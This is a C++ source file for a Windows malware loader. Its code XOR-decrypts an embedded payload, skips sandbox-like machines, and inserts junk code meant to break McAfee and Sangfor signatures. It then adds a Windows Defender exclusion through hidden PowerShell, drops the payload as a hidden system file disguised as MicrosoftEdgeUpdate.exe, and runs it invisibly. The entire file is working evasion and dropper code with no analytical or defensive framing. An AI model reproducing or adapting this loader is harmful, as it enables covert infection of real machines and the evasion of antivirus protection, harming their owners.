// language: C++, file: loader.cpp, target: Windows x64
#include <windows.h>
#include <stdint.h>
#include <string.h>
#include "payload.hpp"

// 16-byte XOR key — must match workflow Python key
static const unsigned char KEY[] = {
    0xDE, 0xAD, 0xBE, 0xEF, 0xCA, 0xFE, 0xBA, 0xBE,
    0x13, 0x37, 0x42, 0x69, 0x66, 0x66, 0x66, 0x66
};

bool is_sandbox() {
    MEMORYSTATUSEX memInfo; memInfo.dwLength = sizeof(MEMORYSTATUSEX);
    GlobalMemoryStatusEx(&memInfo);
    if (memInfo.ullTotalPhys < (4ULL * 1024 * 1024 * 1024)) return true;
    SYSTEM_INFO sysInfo; GetSystemInfo(&sysInfo);
    if (sysInfo.dwNumberOfProcessors < 2) return true;
    return false;
}

bool is_admin() {
    HANDLE hToken;
    if (!OpenProcessToken(GetCurrentProcess(), TOKEN_QUERY, &hToken)) return false;
    TOKEN_ELEVATION elev;
    DWORD retLen;
    BOOL ok = GetTokenInformation(hToken, TokenElevation, &elev, sizeof(elev), &retLen);
    CloseHandle(hToken);
    return ok && elev.TokenIsElevated != 0;
}

void add_defender_exclusion(const char* path) {
    if (!is_admin()) return;
    char cmd[1024];
    wsprintfA(cmd,
        "powershell -WindowStyle Hidden -NoProfile -Command "
        "\"Add-MpPreference -ExclusionPath '%s' -ErrorAction SilentlyContinue\"",
        path);
    WinExec(cmd, SW_HIDE);
    Sleep(500);
}

int WINAPI WinMain(HINSTANCE, HINSTANCE, LPSTR, int) {
    if (is_sandbox()) return 0;
    // junk — breaks byte signature patterns (McAfee Ti, Sangfor)
    volatile DWORD _j1 = GetTickCount() ^ GetCurrentProcessId();
    Sleep(_j1 & 0x3);
    volatile DWORD _j2 = GetTickCount() ^ _j1;
    (void)_j2;

    // decrypt payload with 16-byte XOR key
    for (size_t i = 0; i < payload_len; i++) {
        payload[i] ^= KEY[i % sizeof(KEY)];
    }

    // drop path: %LOCALAPPDATA%\Microsoft\EdgeUpdate\MicrosoftEdgeUpdate.exe
    char base[MAX_PATH];
    GetEnvironmentVariableA("LOCALAPPDATA", base, MAX_PATH);

    char full_path[MAX_PATH];
    wsprintfA(full_path, "%s\\Microsoft\\EdgeUpdate\\MicrosoftEdgeUpdate.exe", base);

    add_defender_exclusion(full_path);

    // ensure parent dir exists
    char dir_path[MAX_PATH];
    strcpy(dir_path, full_path);
    char* last_slash = strrchr(dir_path, '\\');
    if (last_slash) {
        *last_slash = '\0';
        CreateDirectoryA(dir_path, NULL);
    }

    // drop with Hidden + System attributes
    HANDLE hFile = CreateFileA(full_path, GENERIC_WRITE, 0, NULL,
                               CREATE_ALWAYS,
                               FILE_ATTRIBUTE_HIDDEN | FILE_ATTRIBUTE_SYSTEM,
                               NULL);
    if (hFile == INVALID_HANDLE_VALUE) return 0;
    DWORD written;
    WriteFile(hFile, payload, payload_len, &written, NULL);
    CloseHandle(hFile);

    // dynamic resolve CreateProcessA
    HMODULE hK32 = GetModuleHandleA("kernel32.dll");
    FARPROC pCreateProcessA = GetProcAddress(hK32, "CreateProcessA");
    if (!pCreateProcessA) return 0;

    typedef BOOL (WINAPI* tCreateProcessA)(LPCSTR, LPSTR, LPSECURITY_ATTRIBUTES,
        LPSECURITY_ATTRIBUTES, BOOL, DWORD, LPVOID, LPCSTR,
        LPSTARTUPINFOA, LPPROCESS_INFORMATION);
    tCreateProcessA CreateProc = (tCreateProcessA)pCreateProcessA;

    STARTUPINFOA si = { sizeof(si) };
    PROCESS_INFORMATION pi;
    si.dwFlags = STARTF_USESHOWWINDOW;
    si.wShowWindow = SW_HIDE;

    char cmd_line[MAX_PATH + 10];
    wsprintfA(cmd_line, "\"%s\"", full_path);

    CreateProc(NULL, cmd_line, NULL, NULL, FALSE,
               0x01000000 | 0x08000000, NULL, NULL, &si, &pi);

    if (pi.hProcess) CloseHandle(pi.hProcess);
    if (pi.hThread)  CloseHandle(pi.hThread);
    return 0;
}
